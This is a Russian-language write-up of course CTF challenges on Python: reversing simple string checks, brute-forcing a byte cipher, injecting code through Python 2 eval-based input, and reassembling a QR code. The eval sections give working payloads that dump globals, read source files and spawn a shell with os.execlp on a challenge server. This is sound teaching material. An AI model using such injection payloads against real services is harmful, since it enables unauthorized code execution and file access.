Разбор [задачек по Питону](https://github.com/xairy/mipt-ctf/tree/master/02-python).

# Контест

Решения задачек с контеста лежат [здесь](https://github.com/xairy/mipt-ctf/tree/master/02-python/contest).

# Простые задачи

## simple

В программе происходит две проверки на корректность введенной строки.

Первая сравнивает `line[0::2]` (каждый второй символ исходной строки) с `faa8babcb4d573f1`.
Вторая сравнивает `line[-1:0:-2]` (каждый второй символ исходной строки в обратном порядке начиная с конца) с `bec86ad48f2419bf`.

Нужно восстановить строку из этих фрагментов.
Это можно сделать ручками, а можно воспользоваться тем же Питоном.

```
>>> a = 'faa8babcb4d573f1'
>>> b = 'bec86ad48f2419bf'
>>> b = b[::-1]
>>> zip(a, b)
[('f', 'f'), ('a', 'b'), ('a', '9'), ('8', '1'), ('b', '4'), ('a', '2'), ('b', 'f'), ('c', '8'), ('b', '4'), ('4', 'd'), ('d', 'a'), ('5', '6'), ('7', '8'), ('3', 'c'), ('f', 'e'), ('1', 'b')]
>>> ''.join([''.join(x) for x in zip(a, b)])
'ffaba981b4a2bfc8b44dda56783cfe1b'
```

```
$ ./simple.py 
ffaba981b4a2bfc8b44dda56783cfe1b
Success!
```

## bitwise

Эта программа считывает строку, побайтно шифрует ее, записывает ее в `user_arr` и затем сравнивает с `verify_arr`.
Как вариант, можно разобраться с тем, как именно шифруется каждый байт и по зашифрованному значению восстановить исходное.

Мы пойдем другим путем.
У байта может быть 256 различных значений.
Попробуем зашифровать каждое из этих значений, используя тот же самый алгоритм, которым шифруется введенная строка.
Сравнивая эти значения с каждым из чисел в списке `verify_arr`, мы восстановим искомую строку.

```
$ cat solve.py
verify_arr = [193, 35, 9, 33, 1, 9, 3, 33, 9, 225]
rv = []
for encrypted_byte in verify_arr:
  for i in xrange(0, 255):
    encrypted_i = ((((i << 5) | (i >> 3)) ^ 111) & 255)
    if encrypted_i == encrypted_byte:
      rv.append(chr(i))
print ''.join(rv)
```

```
$ ./solve.py
ub3rs3cr3t
```

## eval1

Программа просит пользователя просят ввести два числа: `x` и `y`.
После считывания `x` шифруется с помощью символов неизвестного нам флага.
Для получения флага необходимо, чтобы `x` и `y` удовлетворяли условию `y / 6 + 7 - y == x`.

### Решение 1

Поскольку `input` считывает строку и вычисляет от нее `eval`, то можно сделать так: `x` ввести произвольное, а в качестве `y` ввести выражение, которое зависит от `x` и удовлетворяет требуемому условию.

```
$ nc python.picoctf.com 6361
Welcome to mystery math!
Enter number 1> 1.0     
Enter number 2> (x - 7) * 6 / (-5)
Here ya go!  eval_is_best_thing_evar
```

### Решение 2

Другой вариант решения состоит в выводе всех доступных глобальных переменных с помощью функции `globals()`.
Это можно сделать таким образом:

```
$ nc python.picoctf.com 6361
Welcome to mystery math!
Enter number 1> __import__('sys').stdout.write(str(globals()))
{'__builtins__': <module '__builtin__' (built-in)>, '__file__': '/home/py1/task1.py', '__package__': None, 'flag': 'eval_is_best_thing_evar', '__name__': '__main__', '__doc__': None}Traceback (most recent call last):
  File "/home/py1/task1.py", line 9, in <module>
    x = x*x + ord(flag[0]) * ord(flag[1]) + ord(flag[2]) * x
TypeError: unsupported operand type(s) for *: 'NoneType' and 'NoneType'
```

Можно заметить, что программа упала с ошибкой (`write` вернул `None`, а программа ожидала число и хотела использовать операцию умножения), но сначала все-таки вывела все глобальные переменные.

### Решение 3

Еще одно решение состоит в прочтении файла с исходным кодом сервиса.
Для начала нужно узнать как называется файл:

```
$ nc python.picoctf.com 6361
Welcome to mystery math!
Enter number 1> __import__('sys').stdout.write(str(__import__('os').listdir(__import__('os').getcwd())))
['run.sh', 'task1.py']Traceback (most recent call last):
  File "/home/py1/task1.py", line 9, in <module>
    x = x*x + ord(flag[0]) * ord(flag[1]) + ord(flag[2]) * x
TypeError: unsupported operand type(s) for *: 'NoneType' and 'NoneType'
```

А теперь можно вывести его содержимое:

```
$ nc python.picoctf.com 6361
Welcome to mystery math!
Enter number 1> __import__('sys').stdout.write(open('task1.py').read())
#!/usr/bin/python -u
# task1.py
print "Welcome to mystery math!"

flag = "eval_is_best_thing_evar"

while True:
  x = input("Enter number 1> ")
  x = x*x + ord(flag[0]) * ord(flag[1]) + ord(flag[2]) * x
  y = input("Enter number 2> ")
  if y / 6 + 7 - y == x:
    print "Here ya go! ", flag
    exit(0)
  else:
    print "Your lucky number is ", x - y
Traceback (most recent call last):
  File "/home/py1/task1.py", line 9, in <module>
    x = x*x + ord(flag[0]) * ord(flag[1]) + ord(flag[2]) * x
TypeError: unsupported operand type(s) for *: 'NoneType' and 'NoneType'
```

### Решение 4

Также можно получить доступ к консоли и прочитать файл оттуда:

```
$ nc python.picoctf.com 6361
Welcome to mystery math!
Enter number 1> __import__('os').execlp('sh', 'sh')
ls
run.sh
task1.py
cat task1.py
#!/usr/bin/python -u
# task1.py
print "Welcome to mystery math!"

flag = "eval_is_best_thing_evar"

while True:
  x = input("Enter number 1> ")
  x = x*x + ord(flag[0]) * ord(flag[1]) + ord(flag[2]) * x
  y = input("Enter number 2> ")
  if y / 6 + 7 - y == x:
    print "Here ya go! ", flag
    exit(0)
  else:
    print "Your lucky number is ", x - y
```

## eval2

Эта программа предлагает юзеру ввести 5 любых цифр, разделенных запятой.
Они по одной сравниваются с 5 случайно сгенеренными неизвестными цифрами, и программа выводит результат сравнения.

Внимательно посмотрев на исходник, можно понять, что программа примет не только разделенные запятыми цифры, но и любую строку длины 5.
В качестве этой строки можно воспользоваться срезом неизвестной строки flag.
Перебрав несколько таких срезов, можно посимвольно собрать эту строку.

```
$ nc python.picoctf.com 6362
Master Mind Game
I've set my code. Guess it!
Rules: You should input your guesses as 5 digits separated by commas.
       I will respond by marking the correct digits with a 2, marking
       digits in the wrong place with a 1, and marking wrong digits 0.
guess> flag[0:5]
 --------------------- 
 | i | _ | a | r | e | 
 --------------------- 
 --------------------- 
 | 0 | 0 | 0 | 0 | 0 | 
 ---------------------
...
guess> flag[20:25]
 --------------------- 
 | r | m | i | n | d | 
 --------------------- 
 --------------------- 
 | 0 | 0 | 0 | 0 | 0 | 
 --------------------- 
guess> flag[21:26]
You must guess a 5-digit code!
```

Решения 2-4 из задачи eval1 тут тоже работают.

## eval3

В этой задачке возможность импортировать модули с помощью встроенной функции `__import__` у нас отобрали.
Но зато оставили нам уже заимпортированный модуль `path`.

Если внимательно посмотреть на его атрибуты с помощью функции `dir`, то можно заметить, что `path` содержит ссылку на модуль `os`:

```
$ python
Python 2.7.6 (default, Mar 22 2014, 22:59:56) 
[GCC 4.8.2] on linux2
Type "help", "copyright", "credits" or "license" for more information.
>>> from os import path
>>> dir(path)
['__all__', '__builtins__', '__doc__', '__file__', '__name__', '__package__', '_joinrealpath', '_unicode', '_uvarprog', '_varprog', 'abspath', 'altsep', 'basename', 'commonprefix', 'curdir', 'defpath', 'devnull', 'dirname', 'exists', 'expanduser', 'expandvars', 'extsep', 'genericpath', 'getatime', 'getctime', 'getmtime', 'getsize', 'isabs', 'isdir', 'isfile', 'islink', 'ismount', 'join', 'lexists', 'normcase', 'normpath', 'os', 'pardir', 'pathsep', 'realpath', 'relpath', 'samefile', 'sameopenfile', 'samestat', 'sep', 'split', 'splitdrive', 'splitext', 'stat', 'supports_unicode_filenames', 'sys', 'walk', 'warnings']
```

А значит можно все также воспользоваться функцией `execlp` и получить доступ к консоли:

```
$ nc python.picoctf.com 6363
Welcome to the food menu!
Which description do you want to read?
[ 0] $ 7.69 Chicken Asada Burrito
[ 1] $ 6.69 Beef Chow Mein
[ 2] $ 10.49 MeatBurger Deluxe
> path.os.execlp('sh', 'sh')
ls
run.sh
task3.py
your_flag_here
cat your_flag_here
eval_is_super_OSsome
```

http://jonathanzong.com/picoctf/2013/05/08/python-eval-3-110

## eval4

http://jonathanzong.com/picoctf/2013/05/08/python-eval-4-130

## eval5

http://jonathanzong.com/picoctf/2013/05/07/python-eval-5-140

## qrcode

В этой задачке нам предлагают собрать [QR код](https://ru.wikipedia.org/wiki/QR-%D0%BA%D0%BE%D0%B4) из нескольких фрагментов.
При решении будем отталкиваться от предположения, что фрагменты не были случайным образом повернуты, а были только перемешаны.

### Решение 1

Исходя из общих представлений о том, как должен выглядеть валидный QR код, можно сразу поставить на места угловые фрагменты:

![](images/qr-code-corners.png)

Порядок остальных фрагментов можно перебрать с помощью небольшого скрипта на Питоне:

```
#!/usr/bin/python

import itertools
from PIL import Image
from qrtools import QR

side = 275

src = {}

for i in xrange(1, 10):
  name = str(i) + '.png'
  src[i] = Image.open(name)

def perm_to_layout(perm):
  layout = [
    [5,       perm[0], 6      ],
    [perm[1], perm[2], perm[3]],
    [2,       perm[4], 7      ]
  ]
  return layout

def layout_to_picture(layout):
  dst = Image.new('RGB', (3 * side, 3 * side), 'white')
  for y, row in enumerate(layout):
    for x, elem in enumerate(row):
      dst.paste(src[elem], (x * side, y * side))
  return dst

def picture_to_code(pic_name):
  code = QR(filename=pic_name)
  if code.decode():
    return code.data
  return None

for perm in itertools.permutations([1, 3, 4, 8, 9]):
  print perm
  layout = perm_to_layout(perm)
  pic = layout_to_picture(layout)
  pic.save('tmp.png')
  code = picture_to_code('tmp.png')
  if code != None:
    print 'Success: ' + code
  else:
    print 'Fail!'
```

```
$ ./decode.py 
(1, 3, 4, 8, 9)
Fail!
...
(9, 8, 1, 4, 3)
Success: flag{629cb67311001637c4fb6258ad0e0285ddd4c584f73bbc6eb4490120e2aced4c}
...
(9, 8, 4, 3, 1)
Fail!
```

### Решение 2

На самом деле, область, используемая для детектирования QR кода, выглядит так:

![](http://habrastorage.org/storage1/c414d5a9/8bfbe1ca/77b1f590/94219f40.png)

В соответствии с этим, можно однозначно поставить в верхний ряд фрагмент 9, а в левый столбец - либо фрагмент 1, либо фрагмент 8:

![](images/qr-code-detection-1.png)

![](images/qr-code-detection-2.png)

Порядок остальных фрагментов можно перебрать руками, благо вариантов не так много.